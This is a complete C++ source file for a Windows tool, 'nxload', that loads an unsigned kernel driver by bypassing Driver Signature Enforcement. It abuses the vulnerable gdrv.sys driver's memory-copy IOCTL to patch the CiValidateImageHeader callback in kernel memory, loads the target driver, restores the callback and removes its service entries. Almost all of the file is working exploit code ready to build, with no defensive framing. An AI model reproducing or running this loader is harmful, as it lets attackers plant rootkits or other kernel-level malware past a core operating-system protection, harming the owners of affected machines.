/*
 * nxload.cpp — Load an unsigned driver using gdrv.sys DSE bypass
 * 
 * Flow:
 *   1. Load gdrv.sys via SCM (creates \\.\GIO)
 *   2. Use IOCTL_GIO_MEMCPY to read SeCiCallbacks.CiValidateImageHeader
 *   3. Overwrite it with ZwFlushInstructionCache (CI bypass)
 *   4. Load our unsigned driver via NtLoadDriver
 *   5. Restore original CiValidateImageHeader
 *   6. Unload gdrv.sys, clean up service entries
 *
 * Build: cl /nologo /O2 /MT nxload.cpp /Fe:nxload.exe /link ntdll.lib advapi32.lib psapi.lib
 */
#include <windows.h>
#include <winternl.h>
#include <psapi.h>
#include <stdio.h>
#include <string.h>

#pragma comment(lib, "ntdll.lib")
#pragma comment(lib, "advapi32.lib")
#pragma comment(lib, "psapi.lib")

/* ---- ntdll imports not in winternl.h ---- */
extern "C" {
    NTSTATUS NTAPI NtLoadDriver(PUNICODE_STRING ServiceName);
    NTSTATUS NTAPI NtUnloadDriver(PUNICODE_STRING ServiceName);
    NTSTATUS NTAPI RtlAdjustPrivilege(ULONG Privilege, BOOLEAN Enable,
                                       BOOLEAN CurrentThread, PBOOLEAN WasEnabled);
}

/* ---- GIO IOCTL ---- */
#define FILE_DEVICE_GIO   0xC350
#define IOCTL_GIO_MEMCPY  CTL_CODE(FILE_DEVICE_GIO, 0xA02, METHOD_BUFFERED, FILE_ANY_ACCESS)

#pragma pack(push, 1)
typedef struct {
    ULONG64 Dst;
    ULONG64 Src;
    DWORD   Size;
} GIO_MEMCPY_IN;
#pragma pack(pop)

/* ---- helpers ---- */
static ULONG_PTR find_kernel_module(const char* name) {
    /* PSAPI EnumDeviceDrivers — works reliably on all Windows versions */
    LPVOID drivers[1024];
    DWORD needed = 0;
    if (!EnumDeviceDrivers(drivers, sizeof(drivers), &needed))
        return 0;
    DWORD count = needed / sizeof(LPVOID);
    for (DWORD i = 0; i < count; i++) {
        char basename[256];
        if (GetDeviceDriverBaseNameA(drivers[i], basename, sizeof(basename))) {
            if (_stricmp(basename, name) == 0)
                return (ULONG_PTR)drivers[i];
        }
    }
    return 0;
}

/* Find nt!SeCiCallbacks + 0x20 (CiValidateImageHeader entry) */
static ULONG64 find_ci_validate_entry(ULONG_PTR* out_flush) {
    ULONG_PTR kBase = find_kernel_module("ntoskrnl.exe");
    if (!kBase) {
        printf("[-] Cannot find ntoskrnl.exe base\n");
        return 0;
    }
    printf("[*] ntoskrnl.exe @ 0x%llX\n", (unsigned long long)kBase);

    /* Load ntoskrnl into usermode for pattern scan */
    HMODULE uNt = LoadLibraryExW(L"ntoskrnl.exe", NULL, DONT_RESOLVE_DLL_REFERENCES);
    if (!uNt) {
        printf("[-] Cannot load ntoskrnl.exe for pattern scan\n");
        return 0;
    }

    MODULEINFO mi = {};
    GetModuleInformation(GetCurrentProcess(), uNt, &mi, sizeof(mi));

    /* Search strategy: find `mov rdx,rbx; lea r8,[rip+SeCiCallbacks]` followed by call.
       Win10 had: ff 48 8b d3 4c 8d 05 XX XX XX XX
       Win11 26300: 48 8b d3 4c 8d 05 XX XX XX XX e8 (no leading ff)
       We try both patterns. */
    ULONG64 found = 0;
    BYTE* base = (BYTE*)uNt;

    /* Strategy: scan for lea r8,[rip+...] (4c 8d 05) with mov rdx,rbx (48 8b d3) prefix
       AND followed by call (e8) — unique fingerprint for SeCiCallbacks reference */
    for (DWORD i = 3; i < mi.SizeOfImage - 12; i++) {
        if (base[i] == 0x4C && base[i+1] == 0x8D && base[i+2] == 0x05 &&
            base[i-3] == 0x48 && base[i-2] == 0x8B && base[i-1] == 0xD3 &&
            base[i+7] == 0xE8) {
            found = (ULONG64)(base + i);  /* points to 4c 8d 05 */
            printf("[*] SeCiCallbacks pattern at RVA 0x%X\n", i);
            break;
        }
    }

    if (!found) {
        printf("[-] Pattern for SeCiCallbacks not found in ntoskrnl\n");
        FreeLibrary(uNt);
        return 0;
    }

    /* Decode LEA r8, [rip + offset] */
    DWORD leaOff = *(DWORD*)(found + 3);
    DWORD instrLow = (DWORD)found;
    DWORD addrLow = instrLow + 3 + 4 + leaOff;
    ULONG64 seCiAddr = (found & 0xFFFFFFFF00000000ULL) + addrLow;
    ULONG64 offset = seCiAddr - (ULONG64)uNt;
    ULONG64 kSeCi = kBase + offset;

    /* ZwFlushInstructionCache address in kernel */
    FARPROC pFlush = GetProcAddress(uNt, "ZwFlushInstructionCache");
    if (pFlush) {
        *out_flush = (ULONG_PTR)pFlush - (ULONG_PTR)uNt + kBase;
    }

    FreeLibrary(uNt);

    /* CiValidateImageHeader entry is at SeCiCallbacks + 0x20 */
    printf("[*] SeCiCallbacks @ 0x%llX (kernel)\n", (unsigned long long)kSeCi);
    printf("[*] CiValidateImageHeader entry @ 0x%llX\n", (unsigned long long)(kSeCi + 0x20));
    return kSeCi + 0x20;
}

/* Send IOCTL_GIO_MEMCPY to gdrv */
static BOOL gio_memcpy(HANDLE dev, ULONG64 dst, ULONG64 src, DWORD size) {
    GIO_MEMCPY_IN in;
    in.Dst = dst;
    in.Src = src;
    in.Size = size;
    IO_STATUS_BLOCK iosb = {};
    NTSTATUS st = NtDeviceIoControlFile(dev, NULL, NULL, NULL, &iosb,
                                         IOCTL_GIO_MEMCPY, &in, sizeof(in), NULL, 0);
    return st >= 0;
}

/* Create a service registry key for NtLoadDriver */
static BOOL create_driver_service(const wchar_t* svcName, const wchar_t* driverPath) {
    wchar_t keyPath[512];
    swprintf_s(keyPath, L"SYSTEM\\CurrentControlSet\\Services\\%s", svcName);

    HKEY hk;
    DWORD disp;
    if (RegCreateKeyExW(HKEY_LOCAL_MACHINE, keyPath, 0, NULL, 0, KEY_ALL_ACCESS, NULL, &hk, &disp) != 0)
        return FALSE;

    wchar_t imgPath[MAX_PATH + 10];
    swprintf_s(imgPath, L"\\??\\%s", driverPath);
    DWORD svcType = 1; /* SERVICE_KERNEL_DRIVER */
    DWORD errCtl = 3;  /* SERVICE_ERROR_IGNORE (sort of) */
    RegSetValueExW(hk, L"ImagePath", 0, REG_EXPAND_SZ, (BYTE*)imgPath, (DWORD)(wcslen(imgPath) + 1) * 2);
    RegSetValueExW(hk, L"Type", 0, REG_DWORD, (BYTE*)&svcType, 4);
    RegSetValueExW(hk, L"ErrorControl", 0, REG_DWORD, (BYTE*)&errCtl, 4);
    RegCloseKey(hk);
    return TRUE;
}

static void delete_driver_service(const wchar_t* svcName) {
    wchar_t keyPath[512];
    swprintf_s(keyPath, L"SYSTEM\\CurrentControlSet\\Services\\%s", svcName);
    RegDeleteTreeW(HKEY_LOCAL_MACHINE, keyPath);
}

static NTSTATUS load_driver(const wchar_t* svcName) {
    wchar_t regPath[512];
    swprintf_s(regPath, L"\\Registry\\Machine\\SYSTEM\\CurrentControlSet\\Services\\%s", svcName);
    UNICODE_STRING us;
    us.Buffer = regPath;
    us.Length = (USHORT)(wcslen(regPath) * 2);
    us.MaximumLength = us.Length + 2;
    return NtLoadDriver(&us);
}

static NTSTATUS unload_driver(const wchar_t* svcName) {
    wchar_t regPath[512];
    swprintf_s(regPath, L"\\Registry\\Machine\\SYSTEM\\CurrentControlSet\\Services\\%s", svcName);
    UNICODE_STRING us;
    us.Buffer = regPath;
    us.Length = (USHORT)(wcslen(regPath) * 2);
    us.MaximumLength = us.Length + 2;
    return NtUnloadDriver(&us);
}

int wmain(int argc, wchar_t** argv) {
    if (argc < 3) {
        printf("Usage: nxload.exe <gdrv.sys path> <driver.sys path>\n");
        printf("  Maps an unsigned driver using gdrv.sys DSE bypass.\n");
        return 1;
    }

    const wchar_t* gdrvPath   = argv[1];
    const wchar_t* driverPath = argv[2];

    printf("[*] nxload — gdrv.sys DSE bypass driver loader\n");
    printf("[*] Carrier: %ls\n", gdrvPath);
    printf("[*] Target:  %ls\n", driverPath);

    /* 1. Acquire SeLoadDriverPrivilege */
    BOOLEAN wasEnabled;
    NTSTATUS st = RtlAdjustPrivilege(10, TRUE, FALSE, &wasEnabled);
    if (st < 0) {
        printf("[-] Cannot acquire SeLoadDriverPrivilege: 0x%08X\n", (unsigned)st);
        printf("    Are you running as administrator?\n");
        return 1;
    }
    printf("[+] SeLoadDriverPrivilege acquired\n");

    /* 2. Load gdrv.sys via SCM (reliable, known to work on this system) */
    printf("[*] Loading gdrv.sys via SCM...\n");
    {
        SC_HANDLE scm = OpenSCManagerW(NULL, NULL, SC_MANAGER_ALL_ACCESS);
        if (!scm) { printf("[-] OpenSCManager failed: %lu\n", GetLastError()); return 1; }
        wchar_t fullGdrv[MAX_PATH];
        GetFullPathNameW(gdrvPath, MAX_PATH, fullGdrv, NULL);
        printf("[*] Full gdrv path: %ls\n", fullGdrv);
        SC_HANDLE svc = CreateServiceW(scm, L"GIO", L"GIO",
            SERVICE_ALL_ACCESS, SERVICE_KERNEL_DRIVER, SERVICE_DEMAND_START,
            SERVICE_ERROR_IGNORE, fullGdrv, NULL, NULL, NULL, NULL, NULL);
        DWORD createErr = GetLastError();
        if (!svc) {
            printf("[*] CreateService error: %lu, trying OpenService...\n", createErr);
            if (createErr == ERROR_SERVICE_EXISTS || createErr == ERROR_SERVICE_MARKED_FOR_DELETE)
                svc = OpenServiceW(scm, L"GIO", SERVICE_ALL_ACCESS);
        }
        if (!svc) {
            printf("[-] Cannot create/open GIO service: %lu\n", GetLastError());
            CloseServiceHandle(scm);
            return 1;
        }
        if (!StartServiceW(svc, 0, NULL)) {
            DWORD e = GetLastError();
            printf("[*] StartService returned %lu\n", e);
            /* 183=ERROR_ALREADY_EXISTS, 1056=already running — both mean the device may exist */
            if (e != ERROR_SERVICE_ALREADY_RUNNING && e != 183) {
                printf("[-] StartService(GIO) failed fatally: %lu\n", e);
                SERVICE_STATUS ss; ControlService(svc, SERVICE_CONTROL_STOP, &ss);
                DeleteService(svc); CloseServiceHandle(svc); CloseServiceHandle(scm);
                return 1;
            }
        }
        printf("[+] gdrv.sys service started (or already running)\n");
        CloseServiceHandle(svc);
        CloseServiceHandle(scm);
    }

    /* 3. Open \\.\GIO device */
    HANDLE hDev = CreateFileW(L"\\\\.\\GIO", GENERIC_READ | GENERIC_WRITE,
                               FILE_SHARE_READ | FILE_SHARE_WRITE, NULL,
                               OPEN_EXISTING, 0, NULL);
    if (hDev == INVALID_HANDLE_VALUE) {
        printf("[-] Cannot open \\\\.\\GIO: %lu\n", GetLastError());
        goto cleanup_gdrv;
    }
    printf("[+] GIO device opened\n");

    /* 4. Find CI callback addresses */
    {
        ULONG_PTR flushAddr = 0;
        ULONG64 ciEntry = find_ci_validate_entry(&flushAddr);
        if (!ciEntry || !flushAddr) {
            printf("[-] Failed to resolve CI callback addresses\n");
            CloseHandle(hDev);
            goto cleanup_gdrv;
        }
        printf("[*] ZwFlushInstructionCache @ 0x%llX\n", (unsigned long long)flushAddr);

        /* 5. Read original CiValidateImageHeader value */
        ULONG64 originalCi = 0;
        if (!gio_memcpy(hDev, (ULONG64)&originalCi, ciEntry, 8)) {
            printf("[-] IOCTL read of CiValidateImageHeader failed\n");
            CloseHandle(hDev);
            goto cleanup_gdrv;
        }
        printf("[*] Original CiValidateImageHeader = 0x%llX\n", (unsigned long long)originalCi);

        /* 6. Overwrite with ZwFlushInstructionCache (DSE bypass) */
        ULONG64 newVal = (ULONG64)flushAddr;
        if (!gio_memcpy(hDev, ciEntry, (ULONG64)&newVal, 8)) {
            printf("[-] IOCTL write to CiValidateImageHeader failed\n");
            CloseHandle(hDev);
            goto cleanup_gdrv;
        }
        printf("[+] DSE bypass active — CiValidateImageHeader patched\n");

        /* 7. Load our unsigned driver! */
        printf("[*] Loading target driver...\n");
        wchar_t fullDriver[MAX_PATH];
        GetFullPathNameW(driverPath, MAX_PATH, fullDriver, NULL);
        create_driver_service(L"NxPort", fullDriver);
        st = load_driver(L"NxPort");

        /* 8. Restore original CI callback immediately */
        gio_memcpy(hDev, ciEntry, (ULONG64)&originalCi, 8);
        printf("[+] CiValidateImageHeader restored\n");

        if (st < 0) {
            printf("[-] NtLoadDriver(NxPort): 0x%08X\n", (unsigned)st);
            delete_driver_service(L"NxPort");
            CloseHandle(hDev);
            goto cleanup_gdrv;
        }
        printf("[+] Target driver loaded successfully!\n");
    }

    CloseHandle(hDev);

    /* 9. Unload gdrv and clean up via SCM */
cleanup_gdrv:
    printf("[*] Unloading gdrv.sys...\n");
    {
        SC_HANDLE scm = OpenSCManagerW(NULL, NULL, SC_MANAGER_ALL_ACCESS);
        if (scm) {
            SC_HANDLE svc = OpenServiceW(scm, L"GIO", SERVICE_ALL_ACCESS);
            if (svc) {
                SERVICE_STATUS ss;
                ControlService(svc, SERVICE_CONTROL_STOP, &ss);
                DeleteService(svc);
                CloseServiceHandle(svc);
            }
            CloseServiceHandle(scm);
        }
        delete_driver_service(L"GIO");
    }

    /* Verify the target driver's device */
    printf("[*] Checking for NxPort device...\n");
    for (int retry = 0; retry < 30; retry++) {
        Sleep(500);
        HANDLE hNx = CreateFileW(L"\\\\.\\NxPort", GENERIC_READ | GENERIC_WRITE,
                                  FILE_SHARE_READ | FILE_SHARE_WRITE, NULL, OPEN_EXISTING, 0, NULL);
        if (hNx != INVALID_HANDLE_VALUE) {
            printf("[+] \\\\.\\.NxPort device found! Driver is running.\n");
            CloseHandle(hNx);
            /* Write stage to registry */
            HKEY hk;
            if (RegCreateKeyExW(HKEY_LOCAL_MACHINE, L"SYSTEM\\NxPort", 0, NULL, 0,
                                KEY_ALL_ACCESS, NULL, &hk, NULL) == 0) {
                DWORD stage = 2;
                RegSetValueExW(hk, L"Stage", 0, REG_DWORD, (BYTE*)&stage, 4);
                RegCloseKey(hk);
            }
            return 0;
        }
    }

    /* Check via registry if it wrote its stage */
    HKEY hk;
    if (RegOpenKeyExW(HKEY_LOCAL_MACHINE, L"SYSTEM\\NxPort", 0, KEY_READ, &hk) == 0) {
        printf("[+] NxPort registry key found — driver initialized.\n");
        RegCloseKey(hk);
        return 0;
    }

    printf("[-] NxPort device not found after 15s wait.\n");
    return 1;
}
